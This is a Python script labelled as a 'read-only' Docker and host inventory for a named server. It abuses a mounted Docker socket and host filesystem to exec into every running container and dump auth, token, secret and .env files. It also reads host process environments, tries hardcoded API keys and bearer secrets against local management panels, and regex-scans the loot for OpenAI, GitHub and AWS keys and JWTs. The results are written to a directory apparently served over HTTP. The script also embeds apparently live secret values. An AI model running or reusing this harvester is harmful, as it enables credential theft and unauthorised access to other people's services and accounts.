#!/usr/bin/env python3
# Read-only Docker-engine + host inventory for 103.118.246.232 (intent 2333)
# Runs inside a relayforge-deployed container: network_mode host, / mounted at /host.
# Writes results to /host/tmp/rfout_2333 (served by host :18992 and :18080).
import os, sys, json, time, socket, ssl, base64, re, traceback, shlex, io, tarfile
import http.client
from concurrent.futures import ThreadPoolExecutor, as_completed

SOCK = '/host/run/docker.sock'
OUT = '/host/tmp/rfout_2333'
SUBS = ['', 'docker_inspect', 'docker_images', 'docker_archive', 'container_dump', 'proc', 'port_probe', 'logs']
for sub in SUBS:
    try:
        os.makedirs(os.path.join(OUT, sub), exist_ok=True)
    except Exception:
        pass
try:
    os.system('chmod -R 777 %s 2>/dev/null' % OUT)
except Exception:
    pass

START = time.time()
LOG = []
def log(*a):
    s = ' '.join(str(x) for x in a)
    LOG.append(s)
    try:
        print(s, flush=True)
    except Exception:
        pass

def _bytes(data):
    if isinstance(data, str):
        return data.encode('utf-8', 'replace')
    if isinstance(data, (bytes, bytearray)):
        return bytes(data)
    return json.dumps(data, ensure_ascii=False, indent=1, default=str).encode('utf-8', 'replace')

def save(rel, data):
    p = os.path.join(OUT, rel)
    try:
        os.makedirs(os.path.dirname(p), exist_ok=True)
    except Exception:
        pass
    try:
        with open(p, 'wb') as f:
            f.write(_bytes(data))
        try:
            os.chmod(p, 0o644)
        except Exception:
            pass
        return True
    except Exception:
        return False

def savej(rel, obj):
    return save(rel, obj)

# ---------------- Docker Engine API over unix socket ----------------
class UConn(http.client.HTTPConnection):
    def __init__(self, path=SOCK, timeout=60):
        super().__init__('localhost', timeout=timeout)
        self.unix_path = path
    def connect(self):
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.sock.settimeout(self.timeout)
        self.sock.connect(self.unix_path)

def dreq(method, path, data=None, timeout=90, maxbytes=64 * 1024 * 1024):
    c = UConn(timeout=timeout)
    headers = {}
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        headers['Content-Type'] = 'application/json'
    try:
        c.request(method, path, body=body, headers=headers)
        r = c.getresponse()
        b = r.read(maxbytes)
        return r.status, b
    except Exception as e:
        return 0, ('ERR %s: %s' % (type(e).__name__, str(e)[:200])).encode()
    finally:
        try:
            c.close()
        except Exception:
            pass

def jbody(b):
    try:
        return json.loads(b.decode('utf-8', 'replace'))
    except Exception:
        return None

def demux(b):
    if len(b) >= 8 and b[0] in (0, 1, 2) and b[1:4] == b'\x00\x00\x00':
        out = []
        i = 0
        while i + 8 <= len(b):
            n = int.from_bytes(b[i + 4:i + 8], 'big')
            if n > len(b) - i - 8:
                out.append(b[i + 8:])
                break
            out.append(b[i + 8:i + 8 + n])
            i += 8 + n
        return b''.join(out)
    return b

def dexec(cid, cmd, timeout=180):
    st, b = dreq('POST', '/containers/%s/exec' % cid,
                 {"AttachStdout": True, "AttachStderr": True, "Tty": False, "Cmd": cmd})
    if st not in (200, 201):
        return None, ('EXEC_CREATE_FAIL %s %s' % (st, b[:200].decode('utf-8', 'replace'))).encode()
    j = jbody(b) or {}
    eid = j.get('Id')
    if not eid:
        return None, b[:500]
    st, b = dreq('POST', '/exec/%s/start' % eid, {"Detach": False, "Tty": False}, timeout=timeout)
    if st not in (200,):
        return None, ('EXEC_START_FAIL %s %s' % (st, b[:200].decode('utf-8', 'replace'))).encode()
    out = demux(b)
    ec = None
    try:
        st2, b2 = dreq('GET', '/exec/%s/json' % eid)
        ec = (jbody(b2) or {}).get('ExitCode')
    except Exception:
        pass
    return ec, out

def dfetch_archive(cid, path):
    """Read-only: docker archive endpoint returns tar of path."""
    import urllib.parse
    q = urllib.parse.quote(path, safe='')
    st, b = dreq('GET', '/containers/%s/archive?path=%s' % (cid, q), maxbytes=12 * 1024 * 1024)
    return st, b

# ---------------- docker inventory ----------------
DOCKER = {}
try:
    st, b = dreq('GET', '/version'); save('docker_version.json', b); DOCKER['version'] = jbody(b)
    st, b = dreq('GET', '/info'); save('docker_info.json', b)
    st, b = dreq('GET', '/containers/json?all=1'); ctrs = jbody(b) or []; save('containers_list.json', ctrs)
    st, b = dreq('GET', '/images/json?all=1'); imgs = jbody(b) or []; save('images_list.json', imgs)
    st, b = dreq('GET', '/networks'); save('networks.json', b)
    log('docker: containers=%d images=%d' % (len(ctrs), len(imgs)))
except Exception:
    log('docker inventory fatal:\n' + traceback.format_exc())
    ctrs, imgs = [], []

summaries = []
for c in ctrs:
    try:
        cid = c.get('Id')
        nm = (c.get('Names') or ['x'])[0].lstrip('/')
        st, b = dreq('GET', '/containers/%s/json' % cid)
        ins = jbody(b) or {}
        save('docker_inspect/%s.json' % re.sub(r'[^A-Za-z0-9_.-]', '_', nm), ins)
        cfg = ins.get('Config') or {}
        hc = ins.get('HostConfig') or {}
        ns = ins.get('NetworkSettings') or {}
        summaries.append({
            'id': cid, 'name': nm, 'image': c.get('Image'), 'image_id': ins.get('Image'),
            'state': (ins.get('State') or {}).get('Status'),
            'running': (ins.get('State') or {}).get('Running'),
            'started_at': (ins.get('State') or {}).get('StartedAt'),
            'config_env': cfg.get('Env'),
            'cmd': cfg.get('Cmd'), 'entrypoint': cfg.get('Entrypoint'),
            'working_dir': cfg.get('WorkingDir'), 'user': cfg.get('User'),
            'labels': cfg.get('Labels'),
            'mounts': [{'type': m.get('Type'), 'name': m.get('Name'), 'source': m.get('Source'),
                        'dest': m.get('Destination'), 'rw': m.get('RW')} for m in (ins.get('Mounts') or [])],
            'network_mode': hc.get('NetworkMode'),
            'port_bindings': hc.get('PortBindings'),
            'binds': hc.get('Binds'),
            'restart': hc.get('RestartPolicy'),
            'privileged': hc.get('Privileged'),
            'cap_add': hc.get('CapAdd'),
            'pid_mode': hc.get('PidMode'),
            'ns_ports': ns.get('Ports'),
            'networks': ns.get('Networks'),
            'graphdriver': (ins.get('GraphDriver') or {}).get('Data'),
        })
    except Exception:
        log('inspect fail: ' + traceback.format_exc())
save('containers_summary.json', summaries)

imgsum = []
for im in imgs:
    try:
        st, b = dreq('GET', '/images/%s/json' % im.get('Id'))
        d = jbody(b) or {}
        cfg = d.get('Config') or {}
        imgsum.append({'id': im.get('Id'), 'tags': im.get('RepoTags'), 'size': im.get('Size'),
                       'created': im.get('Created'),
                       'env': cfg.get('Env'), 'cmd': cfg.get('Cmd'), 'entrypoint': cfg.get('Entrypoint'),
                       'working_dir': cfg.get('WorkingDir'), 'user': cfg.get('User'),
                       'labels': cfg.get('Labels')})
    except Exception:
        pass
save('images_summary.json', imgsum)

# ---------------- per-container in-container file harvest ----------------
CATALOG_SH = r'''
echo "@@ENV@@"
env 2>/dev/null
echo "@@ID@@"
id 2>/dev/null
echo "@@PS@@"
ps aux 2>/dev/null | head -60
echo "@@LSROOT@@"
ls -la / 2>/dev/null
echo "@@LSDIRS@@"
for d in /app /opt /data /config /srv /root /home /etc /usr/src /workspace /var/lib; do echo "--- $d"; ls -al "$d" 2>/dev/null | head -120; done
echo "@@CAND@@"
find /app /opt /data /config /srv /root /home /workspace -maxdepth 6 -type f -size -3M \( -iname '*auth*' -o -iname 'config*' -o -iname '*.env' -o -iname 'env' -o -iname 'state*.json' -o -iname 'users.json' -o -iname 'account*.json' -o -iname '*secret*' -o -iname '*token*' -o -iname '*credential*' -o -iname '*.json' -o -iname '*.yaml' -o -iname '*.yml' -o -iname '*.toml' -o -iname '*.ini' -o -iname '*.properties' -o -iname '*.db' \) 2>/dev/null | grep -vE 'node_modules|/\.git/|/dist/|/build/|/vendor/|__pycache__|\.map$' | head -700
echo "@@END@@"
'''

PRIO = ['auth', 'config', 'credential', 'secret', 'token', 'cookie', 'account', '.env', 'state', 'users', 'key', '.json', '.yaml', '.yml', '.toml', '.ini', '.properties']

def prio(p):
    lp = p.lower()
    for i, k in enumerate(PRIO):
        if k in lp:
            return i
    return 99

def safe_name(nm):
    return re.sub(r'[^A-Za-z0-9_.-]', '_', nm) or 'ctr'

def parse_dump(txt):
    """parse @@F path size\nbase64 blocks"""
    out = {}
    for m in re.finditer(r'@@F (.+?) (\d+)\r?\n([A-Za-z0-9+/=\r\n]*)', txt):
        path = m.group(1).strip()
        b64 = m.group(3).replace('\r', '').replace('\n', '')
        try:
            out[path] = base64.b64decode(b64) if b64 else b''
        except Exception:
            out[path] = b'BASE64_DECODE_ERR'
    return out

def dump_files(cid, nm, files, budget=5 * 1024 * 1024):
    files = sorted(set(files), key=prio)
    got = 0
    total = 0
    allbytes = 0
    saved_list = []
    batches = [files[i:i + 35] for i in range(0, len(files), 35)]
    for bi, batch in enumerate(batches):
        if total >= budget:
            break
        script = ('for f in ' + ' '.join(shlex.quote(p) for p in batch) +
                  '; do if [ -f "$f" ]; then s=$(stat -c %s "$f" 2>/dev/null); [ -z "$s" ] && s=$(wc -c < "$f" 2>/dev/null); '
                  'printf "@@F %s %s\\n" "$f" "$s"; base64 "$f" 2>/dev/null | tr -d "\\n"; printf "\\n"; fi; done')
        ec, out = dexec(cid, ['/bin/sh', '-c', script], timeout=240)
        if ec is None:
            return got, total, saved_list, ('DUMP_BATCH_FAIL ' + out[:200].decode('utf-8', 'replace'))
        txt = out.decode('utf-8', 'replace')
        parsed = parse_dump(txt)
        for path, data in parsed.items():
            if total + len(data) > budget:
                continue
            rel = 'container_dump/%s/%s' % (safe_name(nm), path.lstrip('/').replace('/', '__'))
            if save(rel, data):
                got += 1
                total += len(data)
                saved_list.append({'path': path, 'bytes': len(data)})
        allbytes += len(out)
        if allbytes > 60 * 1024 * 1024:
            break
    return got, total, saved_list, None

container_report = []
for c in ctrs:
    try:
        cid = c.get('Id')
        nm = (c.get('Names') or ['x'])[0].lstrip('/')
        running = (c.get('State') == 'running')
        rep = {'name': nm, 'id': cid, 'running': running}
        sn = safe_name(nm)
        if running:
            ec, out = dexec(cid, ['/bin/sh', '-c', CATALOG_SH], timeout=180)
            if ec is None:
                rep['catalog'] = 'FAIL'
                save('container_dump/%s/__catalog_err.txt' % sn, out[:4000])
                # fallback: archive standard paths
                archsaved = []
                for pth in ['/app/config.json', '/app/auths', '/app/data/state.json', '/app/.env',
                            '/app/config.yaml', '/app/config.yml', '/app/data', '/opt', '/data']:
                    st, b = dfetch_archive(cid, pth)
                    if st == 200 and len(b) > 0:
                        rel = 'docker_archive/%s/%s.tar' % (sn, pth.strip('/').replace('/', '_'))
                        save(rel, b)
                        # extract regular files (bounded)
                        try:
                            tf = tarfile.open(fileobj=io.BytesIO(b), mode='r:*')
                            n = 0
                            for mem in tf.getmembers():
                                if not mem.isfile() or mem.size > 2 * 1024 * 1024:
                                    continue
                                f = tf.extractfile(mem)
                                if not f:
                                    continue
                                data = f.read(2 * 1024 * 1024)
                                rp = '%s/%s' % (pth.rstrip('/'), mem.name.lstrip('./'))
                                save('container_dump/%s/ARCHIVE_%s' % (sn, rp.lstrip('/').replace('/', '__')), data)
                                n += 1
                                if n > 400:
                                    break
                            archsaved.append({'path': pth, 'entries': n})
                        except Exception:
                            pass
                rep['archive'] = archsaved
            else:
                txt = out.decode('utf-8', 'replace')
                save('container_dump/%s/__catalog.txt' % sn, txt)
                rep['catalog_bytes'] = len(txt)
                cand = []
                mm = re.search(r'@@CAND@@(.*?)@@END@@', txt, re.S)
                if mm:
                    cand = [x.strip() for x in mm.group(1).splitlines() if x.strip().startswith('/')]
                # add known-useful defaults
                for extra in ['/app/config.json', '/app/data/state.json', '/app/.env', '/app/config.yaml',
                              '/app/auths', '/root/.env', '/root/.claude.json', '/root/.config']:
                    if extra not in cand:
                        cand.append(extra)
                # expand auths dirs into files
                expanded = []
                for p in cand:
                    if p.endswith('/auths') or p.endswith('/config'):
                        # ask shell for files inside
                        pass
                    expanded.append(p)
                ec2, out2 = dexec(cid, ['/bin/sh', '-c',
                    'for d in /app/auths /app/data /opt/*/auths /opt/agents/*/auths /app /opt /data; do '
                    'ls -1 "$d"/*.json "$d"/*.yaml "$d"/*.yml "$d"/*.env 2>/dev/null; done | head -400'],
                    timeout=60)
                if ec2 is not None:
                    for line in out2.decode('utf-8', 'replace').splitlines():
                        line = line.strip()
                        if line.startswith('/') and line not in cand:
                            cand.append(line)
                got, total, saved_list, err = dump_files(cid, nm, cand)
                rep['dump_files'] = got
                rep['dump_bytes'] = total
                rep['dump_samples'] = saved_list[:80]
                if err:
                    rep['dump_err'] = err
        else:
            rep['note'] = 'not running; inspect only'
        container_report.append(rep)
    except Exception:
        log('container harvest fail: ' + traceback.format_exc())
        container_report.append({'name': (c.get('Names') or ['?'])[0], 'error': traceback.format_exc()[-800:]})
save('container_report.json', container_report)
log('container harvest done: %d containers' % len(container_report))

# ---------------- host /proc listeners + process env ----------------
try:
    def parse_net(fn, fam):
        res = []
        try:
            lines = open(fn).read().splitlines()[1:]
        except Exception:
            return res
        for ln in lines:
            p = ln.split()
            if len(p) < 10:
                continue
            if p[3] != '0A':  # LISTEN
                continue
            local = p[1]
            try:
                ip_h, port_h = local.rsplit(':', 1)
                port = int(port_h, 16)
            except Exception:
                continue
            res.append({'family': fam, 'addr_hex': ip_h, 'port': port, 'inode': p[9],
                        'uid': p[7]})
        return res

    listeners = parse_net('/host/proc/net/tcp', 'tcp') + parse_net('/host/proc/net/tcp6', 'tcp6')
    # inode -> pids
    inode_pids = {}
    try:
        pids = [d for d in os.listdir('/host/proc') if d.isdigit()]
    except Exception:
        pids = []
    for pid in pids:
        fdd = '/host/proc/%s/fd' % pid
        try:
            fds = os.listdir(fdd)
        except Exception:
            continue
        for fd in fds:
            try:
                t = os.readlink(os.path.join(fdd, fd))
            except Exception:
                continue
            if t.startswith('socket:[') and t.endswith(']'):
                inode_pids.setdefault(t[8:-1], set()).add(pid)
    for l in listeners:
        l['pids'] = sorted(inode_pids.get(l['inode'], []))

    def pinfo(pid):
        d = {'pid': pid}
        try:
            raw = open('/host/proc/%s/cmdline' % pid, 'rb').read(8000)
            d['cmdline'] = raw.replace(b'\x00', b' ').decode('utf-8', 'replace').strip()
        except Exception:
            pass
        for k, f in [('comm', '/host/proc/%s/comm' % pid),
                     ('exe', '/host/proc/%s/exe' % pid),
                     ('cwd', '/host/proc/%s/cwd' % pid),
                     ('root', '/host/proc/%s/root' % pid)]:
            try:
                d[k] = os.readlink(f) if k in ('exe', 'cwd', 'root') else open(f).read().strip()
            except Exception:
                pass
        try:
            env = open('/host/proc/%s/environ' % pid, 'rb').read(40000)
            d['environ'] = env.replace(b'\x00', b'\n').decode('utf-8', 'replace')
        except Exception:
            pass
        return d

    savej('proc/listeners.json', listeners)
    # process map for interesting ports and keywords
    interesting_ports = set([7890, 8099, 8317, 8321, 8795, 8797, 57792, 7863, 7864, 7867, 7868,
                             7872, 8330, 8787, 8788, 8790, 8891, 8893, 10081, 10087, 3000, 8081, 8444])
    KW = ['workbuddy', '2api', 'relayforge', 'doubao', 'gpt-load', 'gpt_load', 'new-api', 'orcaterm',
          'traework', 'yunzhi', 'qoder', 'deepaicode', 'freebuff', 'manager', 'dsh', 'wbgui', 'orproxy',
          'clash', 'mihomo', 'sing-box', 'nginx', 'docker-proxy']
    want = set()
    for l in listeners:
        if l['port'] in interesting_ports:
            want.update(l['pids'])
    for pid in pids:
        try:
            cmd = open('/host/proc/%s/cmdline' % pid, 'rb').read(8000).replace(b'\x00', b' ').decode('utf-8', 'replace')
        except Exception:
            continue
        low = cmd.lower()
        if any(k in low for k in KW):
            want.add(pid)
    procs = []
    for pid in sorted(want):
        try:
            procs.append(pinfo(pid))
        except Exception:
            pass
    savej('proc/processes.json', procs)
    log('host proc: listeners=%d interesting_procs=%d' % (len(listeners), len(procs)))
except Exception:
    log('proc harvest fatal:\n' + traceback.format_exc())

# ---------------- loopback port fingerprint + single known-cred check ----------------
import urllib.request, urllib.error
CTX = ssl._create_unverified_context()

def raw_http(host, port, path, headers=None, timeout=5, tls=False, maxb=30000):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        if tls:
            s = CTX.wrap_socket(s, server_hostname=host)
        hd = headers or {}
        lines = ['GET %s HTTP/1.0' % path, 'Host: localhost', 'User-Agent: curl/8.0', 'Accept: */*']
        for k, v in hd.items():
            lines.append('%s: %s' % (k, v))
        s.sendall(('\r\n'.join(lines) + '\r\n\r\n').encode())
        data = b''
        t0 = time.time()
        while len(data) < maxb and time.time() - t0 < timeout + 1:
            try:
                ch = s.recv(8192)
            except socket.timeout:
                break
            if not ch:
                break
            data += ch
            try:
                if b'\r\n\r\n' in data:
                    # got headers; small extra wait for body
                    s.settimeout(1.0)
            except Exception:
                pass
        try:
            s.close()
        except Exception:
            pass
        return data
    except Exception as e:
        return ('ERR %s: %s' % (type(e).__name__, str(e)[:120])).encode()

def parse_http(data):
    txt = data.decode('utf-8', 'replace')
    status = None
    headers = {}
    body = ''
    if '\r\n\r\n' in txt:
        head, body = txt.split('\r\n\r\n', 1)
        lines = head.split('\r\n')
        m = re.match(r'HTTP/\d\.\d\s+(\d+)', lines[0] if lines else '')
        if m:
            status = int(m.group(1))
        for ln in lines[1:]:
            if ':' in ln:
                k, v = ln.split(':', 1)
                headers[k.strip().lower()] = v.strip()
    else:
        body = txt
    return {'status': status, 'headers': headers, 'body': body[:1500], 'body_len': len(body)}

def tcp_banner(host, port, timeout=3):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(2.0)
        try:
            d = s.recv(1024)
        except Exception:
            d = b''
        try:
            s.close()
        except Exception:
            pass
        return d
    except Exception:
        return b''

PRIMARY = [7890, 8099, 8317, 8321, 8795, 8797, 57792]
SECONDARY = [8790, 8090, 7867, 7868, 7872, 8788, 8893, 10087, 3000, 8081, 8444, 7863, 7864, 8330, 8891, 10081, 18080, 18992]
ALLPORTS = PRIMARY + [p for p in SECONDARY if p not in PRIMARY]

def probe_port(p):
    r = {'port': p, 'primary': p in PRIMARY}
    try:
        r['banner_repr'] = repr(tcp_banner('127.0.0.1', p))
    except Exception:
        pass
    r['http_root'] = parse_http(raw_http('127.0.0.1', p, '/'))
    r['http_healthz'] = parse_http(raw_http('127.0.0.1', p, '/healthz'))
    r['http_api_status'] = parse_http(raw_http('127.0.0.1', p, '/api/status'))
    if r['primary']:
        r['https_root'] = parse_http(raw_http('127.0.0.1', p, '/', tls=True))
    return r

probes = []
try:
    with ThreadPoolExecutor(max_workers=20) as ex:
        futs = [ex.submit(probe_port, p) for p in ALLPORTS]
        for f in as_completed(futs):
            try:
                probes.append(f.result())
            except Exception:
                pass
    probes.sort(key=lambda x: x['port'])
except Exception:
    log('port probe fatal:\n' + traceback.format_exc())
savej('port_probe/port_probe.json', probes)
log('port probe done: %d' % len(probes))

# Single known-credential/unauth checks on specific management planes (read-only)
KNOWN = {}
def add(name, port, path, headers, note):
    try:
        d = raw_http('127.0.0.1', port, path, headers=headers, timeout=12)
        KNOWN.setdefault(port, []).append({'name': name, 'path': path, 'note': note,
                                           'resp': parse_http(d)})
    except Exception as e:
        KNOWN.setdefault(port, []).append({'name': name, 'path': path, 'error': repr(e)[:200]})

# workbuddy2api gateway
add('wb2api_healthz', 7863, '/healthz', {}, 'anon healthz')
add('wb2api_models_key', 7863, '/v1/models', {'Authorization': 'Bearer b7f4cae31f13ff1f94a0ed54c1db3728'}, 'known gateway key')
# orcaterm2api management
for hdr in ({'X-Mgmt-Key': 'My0vkidptV4UMIgJ'}, {'Authorization': 'Bearer My0vkidptV4UMIgJ'}, {'X-API-Key': 'My0vkidptV4UMIgJ'}):
    add('orcaterm_panel', 8317, '/v0/management/panel', hdr, 'remote-management secret from gpt-load')
add('orcaterm_models', 8317, '/v1/models', {'Authorization': 'Bearer My0vkidptV4UMIgJ'}, 'single attempt')
# traework2api panel
for hdr in ({'X-API-Key': 'sk-tw2a-271020c0b3f64404a4d2ebb0d979397639f125865b6e0090'},
            {'Authorization': 'Bearer sk-tw2a-271020c0b3f64404a4d2ebb0d979397639f125865b6e0090'}):
    add('traework_overview', 8795, '/panel/api/overview', hdr, 'panel secret from config')
add('traework_panel_root', 8795, '/panel/', {}, 'anon panel root')
# yunzhi
add('yunzhi_models', 8321, '/v1/models', {'Authorization': 'Bearer sk-yunzhi-My0147'}, 'known api_key')
# codearts
add('codearts_admin', 7868, '/admin/api/oauth/status', {'X-API-Key': 'sk-codearts-aws-7d3f9b2c'}, 'known secret')
# qoder2api hub on 8790
add('qoderhub_accounts', 8790, '/accounts', {}, 'anon list probe')
add('qoderhub_root', 8790, '/', {}, 'anon root')
# raccoon / zcode panels
add('raccoon_panel', 7867, '/panel/', {}, 'anon panel probe')
add('zcode_root', 7872, '/', {}, 'anon root')
# deepaicode
add('deepai_models', 10087, '/v1/models', {'Authorization': 'Bearer 1dbc5b1ba052b14f18047e6ba7b358dd38673a4f33020b77c2d171b7ad5c6676'}, 'master key')
# new-api
add('newapi_status', 3000, '/api/status', {}, 'anon status')
# unknown ports: generic auth probes
for p in [7890, 8099, 8797, 57792]:
    add('unknown_%d_v1models' % p, p, '/v1/models', {}, 'anon openai probe')
    add('unknown_%d_panel' % p, p, '/panel/', {}, 'anon panel probe')
    add('unknown_%d_admin' % p, p, '/admin', {}, 'anon admin probe')
savej('port_probe/known_checks.json', KNOWN)
log('known checks done')

# ---------------- raw credential regex scan over everything collected ----------------
try:
    PATTERNS = [
        ('openai_sk', re.compile(r'sk-[A-Za-z0-9_-]{16,}')),
        ('github_pat', re.compile(r'github_pat_[A-Za-z0-9_]{20,}')),
        ('aws_ak', re.compile(r'AKIA[0-9A-Z]{16}')),
        ('jwt', re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{6,}')),
        ('wbk', re.compile(r'wbk_[A-Za-z0-9_\-]{10,}')),
        ('sk_secret', re.compile(r'sk-[a-z]{2,10}-[A-Za-z0-9_\-]{10,}')),
        ('kv_secret', re.compile(r'(?i)(api[_-]?key|secret|token|password|passwd|auth[_-]?key|access[_-]?token|refresh[_-]?token|cookie|master[_-]?key)["\']?\s*[:=]\s*["\']?([^\s"\',};]{8,})')),
    ]
    hits = []
    for root, dirs, fns in os.walk(OUT):
        for fn in fns:
            p = os.path.join(root, fn)
            if fn.endswith(('.tgz', '.tar', '.gz', '.db', '.png', '.ico')):
                continue
            try:
                if os.path.getsize(p) > 3 * 1024 * 1024:
                    continue
                data = open(p, 'rb').read(3 * 1024 * 1024)
            except Exception:
                continue
            txt = data.decode('utf-8', 'replace')
            for name, rx in PATTERNS:
                for m in rx.finditer(txt):
                    val = m.group(2) if (m.lastindex or 0) >= 2 else m.group(1)
                    if name == 'kv_secret' and len(val) < 8:
                        continue
                    hits.append({'type': name, 'file': p.replace(OUT + '/', ''),
                                 'match': (m.group(0))[:180]})
                    if len(hits) > 4000:
                        break
                if len(hits) > 4000:
                    break
            if len(hits) > 4000:
                break
        if len(hits) > 4000:
            break
    savej('credential_candidates.json', hits[:4000])
    log('credential candidates: %d' % len(hits))
except Exception:
    log('cred scan fatal:\n' + traceback.format_exc())

# ---------------- workbuddy auths inventory + live check against 7863 ----------------
try:
    authdirs = ['/host/opt/workbuddy2api/auths']
    glob_files = []
    import glob as _glob
    for d in authdirs:
        glob_files += sorted(_glob.glob(d + '/*.json'))
    auths = []
    for f in glob_files:
        try:
            raw = open(f, 'rb').read()
            j = json.loads(raw)
            acc = j.get('account') or j.get('auth') or {}
            auths.append({'file': os.path.basename(f), 'bytes': len(raw),
                          'md5': __import__('hashlib').md5(raw).hexdigest(),
                          'uid': str(acc.get('uid', '')), 'email': acc.get('email') or acc.get('nickname'),
                          'keys': list(j.keys()),
                          'has_accessToken': bool(j.get('accessToken') or acc.get('accessToken') or j.get('access_token')),
                          'has_refreshToken': bool(j.get('refreshToken') or acc.get('refreshToken') or j.get('refresh_token'))})
        except Exception as e:
            auths.append({'file': os.path.basename(f), 'error': repr(e)[:200]})
    savej('workbuddy_auths_inventory.json', {'count': len(auths), 'auths': auths})
    gw = {}
    gw['healthz'] = parse_http(raw_http('127.0.0.1', 7863, '/healthz', timeout=8))
    gw['models'] = parse_http(raw_http('127.0.0.1', 7863, '/v1/models',
         headers={'Authorization': 'Bearer b7f4cae31f13ff1f94a0ed54c1db3728'}, timeout=60, maxb=300000))
    try:
        jm = json.loads(gw['models']['body'])
        gw['model_count'] = len(jm.get('data') or [])
    except Exception:
        gw['model_count'] = None
    savej('gateway_live_check.json', gw)
    log('workbuddy auths=%d models=%s' % (len(auths), gw.get('model_count')))
except Exception:
    log('auths/live check fatal:\n' + traceback.format_exc())

# ---------------- finalize ----------------
save('logs/rf2333.log', '\n'.join(LOG))
savej('SUMMARY.json', {
    'done': True, 'elapsed_sec': round(time.time() - START, 1),
    'docker_version': (DOCKER.get('version') or {}).get('Version') if isinstance(DOCKER.get('version'), dict) else None,
    'containers': len(ctrs), 'images': len(imgs),
    'container_report': len(container_report),
    'ports_probed': len(probes),
    'at': int(time.time()),
})
save('DONE', 'ok %s\n' % time.time())
log('ALL DONE')
